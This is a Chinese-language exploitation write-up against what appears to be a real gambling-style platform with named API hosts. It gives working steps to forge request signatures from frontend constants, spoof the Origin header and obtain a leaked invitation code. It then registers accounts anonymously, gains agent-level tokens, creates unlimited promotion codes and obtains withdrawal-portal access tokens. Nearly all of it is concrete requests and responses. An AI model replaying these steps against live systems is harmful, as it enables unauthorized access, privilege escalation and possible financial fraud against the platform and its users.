## 前置
- 无需任何账号/凭据；能访问任一 api 网关（api1/api3/api4/api5 同后端）。
- 签名算法（kb#510 已还原，脚本 sign.py 可直接调用）：
  key = SHA256("comprehensive-next-api-request:" + (Authorization 原值 || "guest"))
  待签串 = "TS={ts}\nnonce={nonce}\nmessageHash={mh}\nbodyHash={bh}"
  mh = b64url(SHA256(canon({method,path,query})))，bh = b64url(SHA256(canon(body)))
- 所有请求带 Origin/Referer: https://<主站域名>（绕过域名校验）。

## 三道闸门与其绕过（逐条实测）
【1 签名闸门】
  无签名 POST /api/Rec/Login/LoginVHBotion → 401 {"errorCode":-10000,"message":"Missing API request signature"}
  按前端固定常量派生密钥离线算 x-ts/x-nonce/x-signature → 200 进入业务校验
  ⇒ 密钥来自前端打包常量，签名校验等价于无。

【2 域名闸门】
  POST /api/Rec/Login/LoginNeedCaptcha 不带 Origin → 400 {"message":"域名信息异常，操作不合法"}
  带 Origin: https://<主站域名> → 200 {"isSuccess":true}
  ⇒ 只看 Origin 头，任意可伪造。

【3 邀请码闸门】
  匿名 POST /api/Rec/Initialize/GetInitializeUrlVH {"h5Type":1}
  → 200 data.correspondData.invitationCode="00032031"
  ⇒ 注册所需邀请码由匿名初始化接口明文下发。无邀请码 / 垃圾码 99999999 → {"isSuccess":false,"message":"邀请码错误"}

## 注册（三步闸门全绕过后）
POST /api/Rec/Account/RegisteredVHBotion
Host: 583-api1.doeuqa.vip
Origin: https://llq6fa.45640399.cc
X-Request-Sign: 1
x-ts: <ms>   x-nonce: <uuid>   x-signature: <签名>
Content-Type: application/json

{"signName":"<任意用户名>","signPassword":"<任意口令>","invitationCode":"00032031",
 "deviceId":"<uuid>","deviceModel":"Chrome 131","operaSystem":"Windows 10",
 "captchaId":"","lotNumber":"","captchaOutput":"","passToken":"","genTime":""}

→ 200 {"isSuccess":true,"errorCode":10000,"data":{
    "signName":"...","isUpgrade":true,"accountType":2,
    "token":"<会员 JWT>","agentToken":"<代理 JWT>","invitationCode":"00111139"}}

token payload: account_id/ system_type=41 / is_super_admin=False / extra={MerchantId,MerchantCode}
agentToken payload: system_type=3, scope=["apis.agent","apis.public","offline_access"]

## 会话有效性确认
GET /api/Rec/Account/Balance  Authorization: Bearer <token>
→ 200 {"isSuccess":true,"data":{"balance":"0","frozen":0,"strongbox":"0","currency":"CNY","coinType":1}}
（四网关 api1/api3/api4/api5 同一 token 全部 200 且回显一致）

## 越权面：会员注册即隐含代理权限
POST /api/agent/Childrens/MyChildren  Authorization: Bearer <agentToken>  {"current":1,"size":20}
→ 200 {"isSuccess":true,"data":{"totalData":{"agentCount":0,"memberCount":0,"teamCount":1},"dataList":[]}}
GET /api/agent/Manage/MyExtraInfo → 200 agentAmount=0
GET /api/agent/Manage/DataList → 200 推广位列表

空 body 即写入推广位：
POST /api/agent/Manage/Create {}  Authorization: Bearer <agentToken>
→ 200 {"isSuccess":true,"errorCode":10000,"data":"00428186"}   ← 8 位邀请码
重复调用依次返回 00055515/02474712/00678523/03347992/04065295/00511523（可无限自助生成）
GET /api/agent/Manage/DataList → 出现该 invitationCode 的真实推广位
   popularizeUrl=https://<推广域>/Uxm8IS6CiL, qrUrl, createTime=2026-11-09 03:37:03

POST /api/agent/Manage/Regulate {} → 200 {"isSuccess":true,"message":"操作成功！"}
POST /api/agent/Transaction/RecyclingHasMoney {} → 200 {"isSuccess":true,"message":"操作成功！"}

## 提现入口凭据（零余额零流水）
GET /api/common/WalletCounter/JumpToWithdraw  Authorization: Bearer <token>
→ 200 data="https://<钱包域>/counter/withdrawal?mchId=10038&subMemberId=<memberId>&accessToken=<...>&randomKey=<...>&payLevel=1&currency=CNY&walletMemberId=<...>&jumpType=1"
（agentToken 调同一接口也给另一枚 accessToken）

## 判据与证伪条件
- 成立：注册响应同时含 token 与 agentToken；agentToken 能调通 /api/agent/*；Manage/Create 返回的 8 位码在 DataList 中形成真实推广位。
- 证伪：agentToken 调任一 /api/agent/* 均 401/403，或 Create 返回的码在 DataList 中查不到。

## 失败常见原因
- 缺 Origin/Referer → 400「域名信息异常」。
- 无邀请码或使用未落地码 → 「邀请码错误」。
- 打错网关节点（部分节点只做调度）→ 换 api1/api3/api4/api5 逐个试。
- /api/cli/* 路径返回 403 边缘 WAF 页（含 _PS-YUL- 请求 ID 与出口 IP 回显）是统一拦截层，不是权限拒绝，别误判为越权失败。